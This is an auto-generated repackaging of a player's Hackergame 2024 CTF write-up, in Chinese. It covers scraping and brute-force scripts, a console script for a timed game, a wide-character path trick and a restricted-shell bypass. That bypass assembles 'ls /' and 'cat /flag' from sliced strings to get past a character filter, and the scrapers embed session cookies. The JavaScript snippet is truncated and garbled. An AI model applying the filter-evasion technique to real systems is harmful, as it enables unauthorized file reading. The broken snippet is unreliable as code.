# 一只白鼠 Hackergame 2024 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C2CC675C23716E0E`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/arat/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/arat/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

采用最笨的方法：给每个input添加value元素即可！ 得到 <REDACTED_FLAG>

## Concept

采用最笨的方法：给每个input添加value元素即可！ 得到 <REDACTED_FLAG>

## Objective

Reproduce the documented solution for 一只白鼠 Hackergame 2024 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 6. 大语言模型会把输入分解为一个一个的 token 后继续计算，请问这个网页的 HTML 源代码会被 Meta 的 Llama 3 70B 模型的 tokenizer 分解为多少个 token？
- 比大小王
- 不宽的宽字符
- PowerfulShell

## Tools

python, file

## Phases

### analysis: 6. 大语言模型会把输入分解为一个一个的 token 后继续计算，请问这个网页的 HTML 源代码会被 Meta 的 Llama 3 70B 模型的 tokenizer 分解为多少个 token？

网页在线版的 Meta Llama 3 70B 模型不管用，每次生成的token数都不一样，而且都不对。不想把模型下到本地自己跑了，所以用的还是爬虫暴力枚举。得到答案为1833 爬虫代码：

```python
import requests
from bs4 import BeautifulSoup as bs

url = "http://{target_ip}:13030/"
headers = {
    "User-Agent" : "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36 Edg/{target_ip}",
    "cookie" : "session=eyJ0b2tlbiI6IjY5ODpNRVVDSVFDY05HMW1odGtmSlMyVmpqK29tcFlYWTMxemxOYitBRkdrZHpwL1VXTXdtUUlnQmtJeDZxcGM2Q1VNRDRzc045enJVaEtJdGFmY0RoWU5FOTdra0svNjNoYz0ifQ.Zy18rA.ufS6RVGb2d5We1XjI4830-SPl4w"
}

for i in range(3000):
    data = {'q1':'3A204','q2':'2682','q3':'程序员的自我修养','q4':'336','q5':'6e90b6','q6':str(i)}
    response = requests.post(url = url , headers = headers , data = data)
    html = response.text

    soup = bs ( html , 'html.parser' )
    alert = soup.find(class_="alert alert-secondary")

    print(i)
    if(alert.text.strip()[9:11]!="95"):
        input()
```

### analysis: 比大小王

小猿口算mini版。首先打开控制台分析html，发现下面有script，直接分析script。可以将答题的完整流程概括为：先比较value1和value2的大小，再将比大小结果存入inputs列表中。答完100道题后就调用submit。 我们尝试写一个控制控件按钮的脚本，但是太慢了根本比不过小孩哥的速度（666这个入开桂了） 虽然直接控制控件会比较慢，但它慢到了不正常的程度。仔细分析script，发现是下面这个延时函数在作祟 这个延时函数在每次提交之后设置了要等至少200ms才能进行下一次提交的限制。所以我们不能走内部函数通道，只能自己写流程。 复制粘贴到console，在倒计时结束后执行即可

```javascript
while(state.score1';
      }
      state.score1++;
      state.inputs.push(choice);
      if(state.score1==100){
        submit(state.inputs);
	    break;
      }
      state.value1 = state.values[state.score1][0];
      state.value2 = state.values[state.score1][1];
}
```

### analysis: 不宽的宽字符

查看源代码，最关键的部分在这 首先将输入的字符数组（char *）转变成宽字符数组（wchar_t *），导入宽字符串后又将其转换成了字符数组（char *）。 这整个过程会将输入的每一个字符（1个byte）先扩展成一个宽字符（2个byte），如果输入的是ascii码，扩展之后会在新增的1个高位byte上补 0x00. 由于大部分机型是小端存储，所以 1byte 低地址存储的应该是低位，即ascii码，高位的 1byte 存储的是 0x00。所以从宽字符串转到普通字符串时，ascii码不变，但每个ascii码后面多了个 0x00，而这又是字符串终止符 ‘\0’ 的ascii码，所以导致如果输入的字符串有ascii码，那么打印输出的字符串只能显示第一个ascii码，后面的都因终止符而不能显示。但如果输入不是ascii码，而是其他的unicode，则可以避免这种情况。中文是一种unicode，它在普通字符数组里存储是占两个字节的，而且是一体的，不会在扩展为宽字符数组时被分成两个1byte并补0x00。利用这个特性，我们就可以将目标输出 Z:\theflag 以两个byte为一组的形式转变为

Documented artifact:
wchar_t buf[256] = { 0 };
    MultiByteToWideChar(CP_UTF8, 0, inputBuffer, -1, buf, sizeof(buf) / sizeof(wchar_t));

    std::wstring filename = buf;

    // Haha!
    filename += L"you_cant_get_the_flag";

    std::wifstream file;
    file.open((char*)filename.c_str());

### exploitation: PowerfulShell

不得不拿出我的这个表情了 这是我想了三天还没想出来而无语失望落魄自嘲的情况下做的表情🤣，不过写出来之后还是很高兴的。 这道题其实很简单，只需要对能获取到的字符串进行字符截取和拼接就可以了。 首先知道几个有用的客观事实： ~是关键，因为/players字符串中包含了 l，s 这两个字符，可以用于截取拼接形成 ls 指令。同时能截取到 / , 这样 \ls /\ 就可以获取根目录下的所有文件名并赋值给变量了。 话不多说，下代码： 得到flag 既然能得到这么多Forbidden chars了，那也可以在PowerfulShell里干更多事了(bushi)

```bash
_1,_2,_3,__ 等下划线开头加上合法字符都可以当作变量
~ 是主目录字符串。在题目中为 /players
$_ 是表示的是打印上一个输入参数行, 当这个命令在开头时, 打印输出文档的绝对路径名。在题目中为input
```

### exploitation: PowerfulShell (command 2)

不得不拿出我的这个表情了 这是我想了三天还没想出来而无语失望落魄自嘲的情况下做的表情🤣，不过写出来之后还是很高兴的。 这道题其实很简单，只需要对能获取到的字符串进行字符截取和拼接就可以了。 首先知道几个有用的客观事实： ~是关键，因为/players字符串中包含了 l，s 这两个字符，可以用于截取拼接形成 ls 指令。同时能截取到 / , 这样 \ls /\ 就可以获取根目录下的所有文件名并赋值给变量了。 话不多说，下代码： 得到flag 既然能得到这么多Forbidden chars了，那也可以在PowerfulShell里干更多事了(bushi)

```bash
_1=~              # _1:'/players'
_2=9$_1           # _2:'9/players'
_3=${_2:1:1}      # _3:'/'
_4=${_1:7:1}      # _4:'s'
_5=${_1:2:1}      # _5:'l'
_6=`$_5$_4 $_3`   # _6: ls / 的输出(bin\nboot\ndev\netc\nflag\nhome\nlib\nlib32\nlib64\nlibx32\nmedia\nmnt\nopt\nplayers\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar)
_7=${_6:15:1}     # _7:'c'
_8=${_1:3:1}      # _8:'a'
_9=${_:4:1}       # _9:'t'
_11=${_6:17:4}    # _11:'flag'
$_7$_8$_9 $_3$_11 # cat /flag
```

### analysis: 千里挑一

遇到这种我就是习惯用爬虫，后来看了题解才知道SQL注入，而且用SQL注入可以得到第二问的flag。看来我还要多学习啊。 爬虫代码： 得到 <REDACTED_FLAG>

```python
import requests
from bs4 import BeautifulSoup
import re

# 发送请求，获取HTML数据
url = "https://chal01-vwgm4v9u.hack-challenge.lug.ustc.edu.cn:8443/list"
header = {
    "User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36 Edg/{target_ip}",
    "cookie":"_ga_R7BPZT6779=GS1.1.1730265026.1.1.1730266203.7.0.88639133; _ga=GA1.1.377643680.1730265027; _ga_Q8WSZQS8E1=GS1.1.1730653535.3.0.1730653540.55.0.1786765759; session=eyJ0b2tlbiI6IjY5ODpNRVVDSVFDY05HMW1odGtmSlMyVmpqK29tcFlYWTMxemxOYitBRkdrZHpwL1VXTXdtUUlnQmtJeDZxcGM2Q1VNRDRzc045enJVaEtJdGFmY0RoWU5FOTdra0svNjNoYz0ifQ.Zy3iRg.qkIJIK6muvyUrPuMy8oe5VMtHTI"
    }
response = requests.get(url,headers=header)
html = response.text

# 解析HTML数据
soup = BeautifulSoup(html, 'html.parser')
links = soup.find_all('a')

for single in links[2:]:
    temp_url = "https://chal01-vwgm4v9u.hack-challenge.lug.ustc.edu.cn:8443/"+single.attrs['href']
    temp_response = requests.get(temp_url,headers=header)
    html_temp=temp_response.text
    links_temp = re.findall("flag\{.*\}",html_temp)
    if(links_temp):
        print(links_temp)
        input("Continue?")
```

### analysis: Easy

这是题目给的变换 在 $3^3$ 的情况下，任何状态经过四次题目源代码给出的变换都会回到原来的状态。所以经过三次变换就可以找到答案。

```python
def convert_switch_array_to_lights_array(switch_array: numpy.array) -> numpy.array:
    lights_array = numpy.zeros_like(switch_array)
    lights_array ^= switch_array
    lights_array[:-1, :, :] ^= switch_array[1:, :, :]
    lights_array[1:, :, :] ^= switch_array[:-1, :, :]
    lights_array[:, :-1, :] ^= switch_array[:, 1:, :]
    lights_array[:, 1:, :] ^= switch_array[:, :-1, :]
    lights_array[:, :, :-1] ^= switch_array[:, :, 1:]
    lights_array[:, :, 1:] ^= switch_array[:, :, :-1]
    return lights_array
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/arat/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/arat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
